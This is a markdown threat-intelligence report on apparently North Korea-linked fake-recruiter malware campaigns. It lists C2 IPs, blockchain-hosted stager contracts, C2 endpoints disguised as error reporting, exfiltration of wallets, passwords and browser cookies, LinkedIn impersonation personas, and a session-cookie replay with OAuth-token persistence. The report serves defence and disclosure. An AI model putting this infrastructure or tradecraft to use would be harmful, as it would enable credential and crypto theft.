| `88.99.212.230` | 1224 | jp-soccer (Variant 1) | Victim `lsof` capture — ESTABLISHED during investigation | Active (2026-03-19) |

Note: `144.172.101.96` resolves to `96.101.172.144.static.cloudzy.com` — Cloudzy/FranTech
infrastructure, distinct from the Hetzner/DigitalOcean hosting used by jp-soccer and bet-poker C2s.

Both jp-soccer C2s share campaign tag `env070722`. The captured session (`104.192.42.117`)
recorded victim index `027` in the C2 storage path (`BK1/027-{hostname}/files/{timestamp}/`),
indicating at least 27 prior victims before the session was captured.

> **Note on VPN loopback:** Several probe attempts returned `127.0.0.1` or the
> probe machine's own IP as the C2 address. This is **not** the real C2 — it is the
> C1 server detecting the probe origin (VPN exit node, datacenter IP, or known
> security research IP range) and returning a loopback address to mislead scanners.
> Successful C2 discovery requires probing from a clean residential or corporate IP.

### BSC blockchain contracts (bet-poker campaign)

| Address | Role | getMemo(1) payload |
|---|---|---|
| `0x5dbBAA6359C115FB0BCA334b06a1109979063972` | Primary payload store | 2196-byte obfuscated JS stager |
| `0x98Ff86eD5B0dDd3C85115845A90A6066C25bedf9` | Secondary contract | Unknown |
| `0xEfcd2e9ca6483147A25a106C654a6E557eb8f916` | Deposit wallet (crypto theft) | N/A |

### Known C2 endpoints

All confirmed C2 servers expose the same API surface. Endpoints 1–3 were known from
static analysis; `/uploadsecond` and `/upload` were confirmed from captured network traffic:

| Method | Path | Purpose | Source |
|---|---|---|---|
| `GET` | `/api/errorMessage` | Primary beacon — polls every 5 s, sends sysInfo + campaignId, receives Stage 3 JS command | Static analysis |
| `POST` | `/api/handleErrors` | Stage 3 agent beacon — registers agentId + system fingerprint | Static analysis |
| `POST` | `/api/reportErrors` | Stage 3 status / error callback | Static analysis |
| `POST` | `/uploadsecond` | Browser and crypto wallet **inventory** — lists installed browsers and wallet paths | Network traffic capture 2026-03-03 |
| `POST` | `/upload` | File **exfiltration** — multipart/form-data upload of stolen files (KeePass `.kdbx`, Chrome `Login Data`, MetaMask LevelDB) | Network traffic capture 2026-03-03 |

The API paths are deliberately disguised as an error-reporting service
(`errorMessage`, `handleErrors`, `reportErrors`) to blend into normal server logs.
Upload paths are separate (`/upload`, `/uploadsecond`) and not named to suggest
file transfer.

---

## Social engineering intelligence

### Confirmed LinkedIn delivery personas

| Persona | Claimed role | Real company | Domain used | Campaign | Status |
|---|---|---|---|---|---|
| "Henry Manukyan" | CTO of 0G.AI | 0G Labs (real, SF, $75M funded) | N/A (used `kosukek748@gmail.com` + Calendly) | jp-soccer V1 | Active |
| "Hector Vega" | Co-Founder at Tirios | Tirios Corporation (real, Austin TX, SEC-registered) | `tirios.tech` (lookalike of `tirios.ai`) | npoint-challenge | Active |

Both personas impersonate employees of **real, funded blockchain companies** — a significant
escalation over fictitious company names. Neither persona exists in the real companies'
leadership teams.

### LinkedIn network infiltration indicators

Analysis of 0G.AI's LinkedIn company network revealed profiles consistent with the
DPRK synthetic identity pipeline documented by GitHub, GitLab, KELA, and CrowdStrike:

- Hispanic-named profiles in HR/recruiter roles (Colombia, Panama, New York)
- Central Asian technical profiles (Kyrgyzstan — borders China, documented DPRK operating base)
- "Henry Manukyan" (the fake recruiter) appears as a **mutual connection** of profiles associated with the company
- Multiple profiles listing "Employment Recruiter" or "Human Resources" roles

### Identity pipeline behavioral evidence

The malware committer email `lauracastaneda8323@gmail.com` follows a pattern found in
YouTube K-pop comment datasets (`gwrxuk/paper_datasets/full_kpop_comment/`):

| YouTube account | Comment | Date | Language |
|---|---|---|---|
| `@lauracastaneda9802` | K-pop video comment (Shindong) | 2023-06-16 | Spanish |
| `@lauracastaneda2492` | K-pop video comment | 2023-03-20 | Spanish |

Same naming convention: `lauracastaneda` + 4 digits. This reveals:
1. **Identity clusters** across platforms (Gmail, YouTube, GitHub, LinkedIn)
2. **Cultural fingerprint**: Korean operatives engaging with Korean pop culture, writing in Spanish to maintain Hispanic personas
3. **Account aging**: YouTube activity (2023) predates malware commits (2025), indicating long-term persona building

### GitHub account compromise TTP (observed in real-time)

During remediation on 2026-03-25, a live session cookie replay attack was observed on
the victim's GitHub account. The attacker used a Chrome session cookie stolen during
the 37-day jp-soccer infection (exfiltrated via `POST /upload` targeting Chrome Cookies):

1. Attacker authenticated as victim without password or 2FA
2. User-Agent: `GitHub Jetski octokit-rest.js Node.js/22.21.1 (darwin)` — automated
3. Spoofed macOS 10_15_7 (Catalina) — consistent with DPRK operator cluster reports
4. When victim deleted compromised repo, attacker **pivoted within 2 minutes** to minting a Copilot Chat App OAuth token with `admin:repo_hook` scope
5. OAuth tokens survive password changes — this was a persistence pivot

**Key lesson:** 2FA does not protect against session cookie replay. Password changes
do not revoke OAuth tokens. Both sessions AND OAuth tokens must be explicitly revoked.

---

## Results directory layout

Scan results from `jp-soccer-scanner` are organised by C1 server domain:

```
jp-soccer-scanner/results/
├── ipcheck-six/                            # 4 scans
├── ip-check-notification-rkb/             # 1 scan
├── oracle-v3-nu-BLOCKED/                  # 1 scan (C1 blocked)
├── auth-puce-tau-BLOCKED/                 # 1 scan (C1 blocked)
├── ip-checking-notification-firebase-2-sigma/  # 1 scan
└── unknown-c1/                            # 2 scans (C1 in .env, not in source)
```

---
